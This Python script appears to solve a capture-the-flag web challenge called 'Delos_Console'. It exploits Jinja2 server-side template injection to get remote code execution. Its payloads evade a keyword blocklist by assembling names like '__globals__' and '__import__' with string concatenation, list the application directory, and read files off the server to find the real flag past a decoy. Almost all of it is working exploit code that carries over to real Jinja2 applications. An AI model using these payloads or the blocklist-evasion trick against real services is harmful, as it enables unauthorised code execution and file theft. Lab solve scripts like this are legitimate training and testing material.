"""Live-verified solve script for Delos_Console.

SSTI (Jinja2, render_template_string on raw user input) -> RCE, in two
stages. The RCE primitive is unchanged from earlier revisions; what
changed is that having it is no longer enough on its own.

Stage 1 enumerates the application directory. Stage 2 reads the file
that enumeration turns up. Guessing the filename does not work any more:
`secret_flag.txt` exists and holds a decoy, so the obvious one-liner --
and the one the previous version of this script used -- returns a
flag-shaped string that does not score.

Usage: python solve.py [http://host:port]
"""
import re
import sys

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8015"
S = requests.Session()

# /generate rejects any submitted template containing certain substrings
# verbatim (__mro__, __subclasses__, __globals__, __builtins__,
# __import__, and the usual exec/eval/popen family) -- the exact literal
# one-liner every SSTI cheatsheet reaches for first. Each blocked name is
# assembled at render time with Jinja2's `~` concatenation operator, so
# the literal text never appears in the request. Classes are located by
# __name__ rather than a hardcoded numeric index, which varies by Python
# and package version.
GADGET = (
    "{% for c in ''.__class__['__mr'~'o__'][1]['__subclas'~'ses__']() %}"
    "{% if c.__name__ == 'catch_warnings' %}"
    "{{ c.__init__['__glo'~'bals__']['__bui'~'ltins__']"
)


def generate(template):
    r = S.post(f"{BASE}/generate", json={"template": template}, timeout=15)
    return r.json()


print(">>> recon: {{ config }}")
recon = generate("{{ config }}")
report = recon.get("report", "")
for hit in re.findall(r"L3m0n\{[0-9a-f]{32}\}", report):
    print(f"    [trap] flag-shaped value in app config: {hit}")
    print("           this is the SECRET_KEY, not the flag")

print("\n>>> stage 1: list the application directory")
listing = generate(GADGET + "['__imp'~'ort__']('os').listdir('/app') }}"
                   "{% endif %}{% endfor %}")
report = listing.get("report", "") or listing.get("error", "")
print(f"    {report.strip()[:400]}")

# Jinja escapes the quotes in the rendered list, so unescape before parsing.
names = re.findall(r"'([^']+)'", report.replace("&#39;", "'").replace("&#34;", '"'))
if not names:
    print("\nstage 1 failed -- no directory listing returned")
    sys.exit(1)

# Anything that is not the app's own source is worth reading. The decoy
# is deliberately the most obvious-looking name in here.
candidates = [n for n in names if n not in ("app.py", "app.pyc", "requirements.txt", "__pycache__")]
print(f"    candidates: {candidates}")

print("\n>>> stage 2: read each candidate")
found = None
for name in candidates:
    result = generate(GADGET + f"['open']('/app/{name}').read() }}}}"
                      "{% endif %}{% endfor %}")
    body = (result.get("report") or "").strip()
    for hit in re.findall(r"L3m0n\{[0-9a-f]{32}\}", body):
        marker = "  <-- decoy" if name == "secret_flag.txt" else ""
        print(f"    /app/{name}: {hit}{marker}")
        if name != "secret_flag.txt":
            found = hit

if found:
    print(f"\nFLAG FOUND: {found}")
    sys.exit(0)

print("\nNo flag recovered.")
sys.exit(1)
